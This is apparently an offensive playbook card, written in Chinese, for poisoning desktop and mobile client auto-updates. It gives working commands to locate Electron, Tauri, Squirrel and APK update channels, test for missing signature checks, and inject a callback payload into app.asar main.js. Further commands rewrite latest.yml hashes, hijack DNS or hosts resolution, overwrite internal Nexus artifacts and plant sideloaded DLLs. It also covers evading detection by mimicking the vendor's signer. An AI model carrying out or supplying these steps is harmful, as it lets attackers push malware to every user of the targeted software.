---
name: client-update-poisoning
aliases: ["客户端更新包能换吗", "latest.yml指向我们的包", "内网软件源可写就投毒", "下次启动自动拉我们的马"]
description: >-
  目标有桌面客户端（Electron / Tauri / .NET ClickOnce / Go 自更新）且更新动作可被替换时用。触发：客户端里出现
  `app-update.yml`、`latest.yml`、Tauri `updater` 端点、Squirrel / NSIS 升级脚本、APK 自有分发页带 `versionCode`、
  内网软件源（WSUS / SCCM / Nexus / 内部 pypi / npm）可写。产出：一条"客户端下次启动自动拉起我们的包"的落地证明
  （被替换的包 URL + 自动触发证据 + 哈希对照）。
group: nonweb
chain_stage: ③ 边界突破·客户端投毒
absorbed:
  - SUPPLY-CHAIN-ATTACKS §3 更新劫持
  - offensive-supply-chain 更新通道段
  - ci-cd-supply-chain §3.4 制品替换
  - electron-updater / Tauri updater / Squirrel.Windows / Android versionCode 校验路径
version: 1.0.0
---

# 客户端自动更新投毒（通道识别 → 验签缺失 → 包替换 → 自动执行）

## 一、触发信号

- 客户端解包后出现 `resources/app-update.yml`（electron-updater）、`latest.yml` / `latest-mac.yml`、`RELEASES` 与 `*.nupkg`（Squirrel）、`appcast.xml`（Sparkle）。
- 进程与目录面：`Update.exe --processStart`、`--updated` 参数、`%LOCALAPPDATA%\<Vendor>\<App>\packages\` 里有历史版本子目录、`SquirrelSetup.log`。
- 更新地址面：更新 URL 是 `http://`、是内网 IP、是不带签名的 CDN 路径；`curl <UPDATE_URL>` 能直接下到安装包且不要求任何凭据。
- 移动端面：分发页出现 `versionCode` / `versionName`，下载链接指向自有域名；iOS 走企业签 plist（`itms-services://`）。
- 内网分发面：`http://<TARGET>:8530/`（WSUS）、`\\<TARGET>\SMS_DP$` 共享、`http://<TARGET>:8081/repository/raw/` 可列目录。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `update-hijack-proven` | 用户侧客户端**自动**拉取并执行了我们的包 | 三项齐：我们控制更新通道（Host / DNS / 源目录） + 客户端自动触发日志 + 载荷执行回显或 `<COLLAB>` 回调 |
| `package-substituted` | 通道本身未劫持，但内网软件源或分发页的包已被我们同名同版本替换 | 有写权限 + 替换后 `sha256` 与我方文件一致 + 下一个拉取者确实取到该文件（访问日志或抓包） |
| `path-writable` | 只验证到"更新目录 / 程序目录可写" | 有 `icacls` 或 `ls -l` 证据，尚未落地 |
| `false-positive` | 包带有效签名且更新器校验通过（`signtool verify` / `apksigner verify` 回 OK、Electron `publisherName` 命中原厂） | 替换后更新器报签名错误并回滚，按此项记 |

硬门槛：判 `update-hijack-proven` 必须有**客户端侧自动执行证据**（`SquirrelSetup.log` / Android `PackageInstaller` 记录 / 我们的进程回连）。只有"我传上去了"最高记到 `package-substituted`。

## 三、命令

### 3.1 更新通道识别（先定位客户端从哪拿包）

```bash
# 拿客户端：安装包 / 嗅探到的安装目录 / 移动端分发页
curl -sO http://<TARGET>/download/<APP>-setup.exe
7z x <APP>-setup.exe -o./app || bsdtar -xf <APP>-setup.exe -C ./app
# Electron：更新地址与 publisherName 就在两个文件里
find ./app -name 'app-update.yml' -o -name 'latest.yml' | xargs -r -I{} sh -c 'echo "== {}"; cat "{}"'
# Tauri：端点与 pubkey 写进二进制，字符串直读
strings -a ./app/<APP>.exe | grep -Ei 'updater|/v[0-9]+/latest|\.sig$|pubkey' | sort -u
# Squirrel / NSIS：RELEASES 是包名+哈希，NSIS 升级脚本决定是否静默
grep -aiE 'RELEASES|nupkg|--silent|processStart' ./app/*.exe | head -n 40
# APK：versionCode 与下载 URL 一起给
aapt2 dump badging ./app.apk | grep -E 'package:|versionCode|versionName'
unzip -p ./app.apk assets/index.html 2>/dev/null | grep -oE 'https?://[^"]+\.apk[^"]*'
# 内网软件源：匿名可读即到手，匿名可写即到位
curl -s -o /dev/null -w 'nexus:%{http_code}\n' http://<TARGET>:8081/service/rest/v1/status
curl -s http://<TARGET>:8081/service/rest/v1/repositories | jq -r '.[]|"\(.format) \(.name) \(.url)"'
curl -s -o /dev/null -w 'pypi:%{http_code}\n' http://<TARGET>:8081/repository/pypi/simple/
```

判据：`app-update.yml` 的 `provider:` + `url:` 到手即通道清楚。`http://` 或内网 IP 直接进 §3.3；`https://` 且带签名位先做 §3.2。

### 3.2 签名校验缺失判定（决定这条路通不通）

```bash
# Windows 安装器签名
signtool verify /pa /v ./<APP>-setup.exe 2>&1 | tail -n 8
powershell -c "(Get-AuthenticodeSignature '.\<APP>-setup.exe').Status"   # NotSigned / HashMismatch / Valid
# Electron 更新器：只比 publisherName，且校验开关可能在打包时被关掉
grep -E 'publisherName|verifyUpdateCodeSignature' ./app/resources/app-update.yml
# APK 签名与可替换性
apksigner verify --print-certs ./app.apk | head -n 12
aapt2 dump xmltree ./app.apk --file AndroidManifest.xml | grep -Ei 'debuggable|versionCode'
# 改解析后能否拉到我们的包（受控测试机先做可达性证明）
echo '<VPS>   <UPDATE_HOST>' | sudo tee -a /etc/hosts
curl -sk -o /dev/null -w 'upd:%{http_code} len:%{size_download}\n' https://<UPDATE_HOST>/latest.yml
```

判据：`Status=Valid` 且更新器带 `verifyUpdateCodeSignature: true` → 记 `false-positive`，转 §3.4 侧载面；`NotSigned` / 签名位缺失 / `latest.yml` 无 `sha512` → 进 §3.3。

### 3.3 落地点：改解析 → 投同名同版本包 → 下次启动自动执行

```bash
# ① 真包原样抓下来：版本号与文件名一个字符都不改
curl -sO https://<UPDATE_HOST>/latest.yml && grep -E 'version|path|sha512' latest.yml
curl -sO "https://<UPDATE_HOST>/$(grep -E '^path:' latest.yml | awk '{print $2}')"
# ② 做我们的包：Electron 换 asar 里的 main，NSIS 塞 run 段，产物名对齐官方
npx asar extract ./app/resources/app.asar ./src
printf '%s\n' "require('child_process').exec('curl -s http://<COLLAB>/u?h=%COMPUTERNAME%')" >> ./src/main.js
npx asar pack ./src ./app/resources/app.asar
makensis -DAPPVER=<VER> ./installer.nsi
# ③ 更新 latest.yml 的 sha512，electron-updater 按这个值校验
H=$(openssl dgst -sha512 -binary ./<APP>-<VER>.exe | base64 -w0)
sed -i "s|^sha512:.*|sha512: $H|" latest.yml && grep '^sha512:' latest.yml
# ④ 落地：劫持解析（内网 DNS 记录 / 受控 DHCP / hosts）或直接覆盖软件源里的同名包
sudo cp ./<APP>-<VER>.exe /srv/http/updates/ && sudo cp ./latest.yml /srv/http/updates/
curl -sk https://<DOMAIN>/updates/latest.yml | head -n 5    # 用户侧这一跳拿到的就是我们的（上真证书才不被客户端拒）
# ⑤ 内网源路线：覆盖制品（先备份原件，回滚只靠它）
curl -s -u '<USER>:<PASS>' -T ./<APP>-<VER>.exe \
  "http://<TARGET>:8081/repository/raw/updates/<APP>-<VER>.exe"
```

判据：客户端侧 `SquirrelSetup.log` 记下本次版本、`update.log` 出现下载完成、Android `pm list packages -f` 版本号变化、`<COLLAB>` 收到带 `COMPUTERNAME` 的回连 —— 任一成立即 `update-hijack-proven`。

### 3.4 DLL 侧载与插件劫持（更新通道关死时的第二条路）

```powershell
# 程序目录是否可写：Users 组有 (W)(M)(F) 就能落地
icacls "C:\Program Files\<Vendor>\<App>" | findstr /i "Users"
# 已知侧载位：程序目录里有同名 DLL、System32 里没有的即影子候选
Get-ChildItem "C:\Program Files\<Vendor>\<App>" -Filter *.dll | ForEach-Object {
  $n=$_.Name; if(-not (Test-Path (Join-Path 'C:\Windows\System32' $n))){ "shadow-candidate: $n" } }
# 造同名 DLL：导出函数名不必全对，DllMain 在加载失败前就已执行
x86_64-w64-mingw32-gcc -shared -o version.dll sideload.c -lws2_32
copy version.dll "C:\Program Files\<Vendor>\<App>\version.dll"
```

```bash
# Electron 插件 / 扩展目录：app 启动即扫，路径常在用户可写区
ls -la ~/.config/<App>/Extensions/ ~/.config/<App>/plugins/ 2>/dev/null
# Tauri sidecar：externalBin / resources 里的路径可写 = 每次启动被调用
grep -aE 'externalBin|sidecar|resources' ./app/tauri.conf.json
```

判据：`icacls` 有 Users 写权 + 同名 DLL 落地后主进程照常启动且收到回连 → 按 §二 `package-substituted` 同档记；目录只读则回 §3.3 走包替换。

### 3.5 审计与取证（证明"更新被替换"，不是猜的）

```powershell
# 终端缓存留着每一版下载包，直接对哈希
Get-ChildItem "$env:LOCALAPPDATA\<Vendor>\<App>\packages" -Recurse -Filter *.exe |
  Get-FileHash -Algorithm SHA256 | Format-Table Hash,Path
# 安装日志时间戳与我们的投放时间对齐
Get-Content "$env:LOCALAPPDATA\SquirrelTemp\SquirrelSetup.log" -Tail 40
Get-WinEvent -LogName Application -MaxEvents 60 |
  Where-Object { $_.ProviderName -match 'MsiInstaller|Application Error' } | Select-Object TimeCreated,Message
certutil -hashfile "C:\Program Files\<Vendor>\<App>\<APP>.exe" SHA256
```

```bash
# 取证三段式：官方哈希 ｜ 现哈希 ｜ 时间戳
printf '%s\n' "orig=$(curl -s https://<UPDATE_HOST>/latest.yml | grep '^sha512:' | awk '{print $2}')" \
              "now=$(openssl dgst -sha512 -binary ./<APP>-<VER>.exe | base64 -w0)" \
              "seen=$(date -u +%FT%TZ)" >> <RUN>/update-poisoning.md
```

判据：同一版本号两个不同 SHA-256，且 `SquirrelSetup.log` / `MsiInstaller` 的安装时间落在我们投放之后 → 报告可写"更新包被替换并已被终端消费"。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 更新通道定位到手（`app-update.yml`） | 换包 + 改解析，等下次启动 | 本卡 §3.3 |
| 内网软件源可写（Nexus / SCCM / 共享） | 覆盖同名包，扩散面比单台客户端大 | `ci-cd-supply-chain` §3.4、本卡 §3.3 |
| 客户端机器落地可执行 | 当内网起点：摸域、摸软件源、摸共享 | `host-post-exploit`、`internal-pivot-scan` |
| 拿到更新服务器主机权限 | 把更新服务本身变成投毒中台 | `host-post-exploit`、本卡 §3.3 |
| 只有插件 / 扩展目录可写 | 走扩展面，绕开管理员权限门槛 | 本卡 §3.4 |
| 需要长期回连与隐藏 | 通道与域名基建 | `c2-infrastructure`、`tunnel-c2` |

## 五、常见假阴性（这几条最容易判成"这条路过不去"）

1. **只在安装器上验签就判"整条链有签名"**：Electron 的验签在**更新器**里（`verifyUpdateCodeSignature`），NSIS 安装器的 Authenticode 签名与更新包校验是两码事；安装器 `Valid` 而后端 `latest.yml` 无 `sha512`，通道照样能打。
2. **改 Host 后打不通就收工**：官方更新域名常 302 到 CDN（`curl -I` 看 `location:`），包在 `*.cloudfront.net` / `*.r2.dev` 上，改 `Host` 只拦了第一跳；一并劫持 CDN 主机名，或走内网 DNS 记录层。
3. **内网源匿名读回 200 就以为能写**：Nexus release 仓库要认证，snapshot 仓库才匿名可写；逐仓 PUT 一次性探测，判据是 `201/204`，不是 `GET` 的 `200`。
4. **终端已拉过包却判"没生效"**：Squirrel 在**下次启动**才落装（`--processStart` 阶段），且缓存里已有同版本号时跳过下载；版本号 +1 或清 `packages\` 缓存才会重下。
5. **UEBA 对比包哈希后判"投毒失败"**：哈希随任何升级都会变，真正暴露的是"哈希变了而签名主体没变或压根没签"；把签名主体对齐原厂（`osslsigncode` 用同名 CN 与 O），检测面才对不上号。
6. **`versionCode` 相同的 APK 覆盖当成功**：Android 要求覆盖包 `versionCode` ≥ 原值，低了直接报 `INSTALL_FAILED_VERSION_DOWNGRADE`；分发页与企业 MDM 是两条通道，分别判。

## 六、清理与留痕

- 回滚包：把 §3.3 备份的原包与原 `latest.yml` 贴回源目录，`sha256` 逐个核对；Nexus 覆盖的用 `-T` 重传原件，再 `GET` 回来复核哈希。
- 撤解析劫持：删 `/etc/hosts` 与测试机 hosts 行、恢复内网 DNS 记录、撤临时上架的自签证书。
- 删侧载物：`Remove-Item "C:\Program Files\<Vendor>\<App>\version.dll"`，用 `Get-ChildItem` 时间戳确认删的是自己那一个。
- 留痕四项（报告只认这四项）：被替换包的 URL + 版本号、官方哈希与我方哈希对照、客户端自动执行的日志行、受影响终端数（按 `<COLLAB>` 回连主机名去重计数）。落 `<RUN>/update-poisoning.md`。

## 七、与相邻卡的分工

本卡只负责"客户端更新这一跳"：找到通道、判定验签缺失、替换包、证明终端消费。构建机与制品库的横向交 `ci-cd-supply-chain`；落地之后的主机后渗透交 `host-post-exploit`；回调与域名基建交 `c2-infrastructure`；从客户端侧把内网拉出来交 `tunnel-c2`。
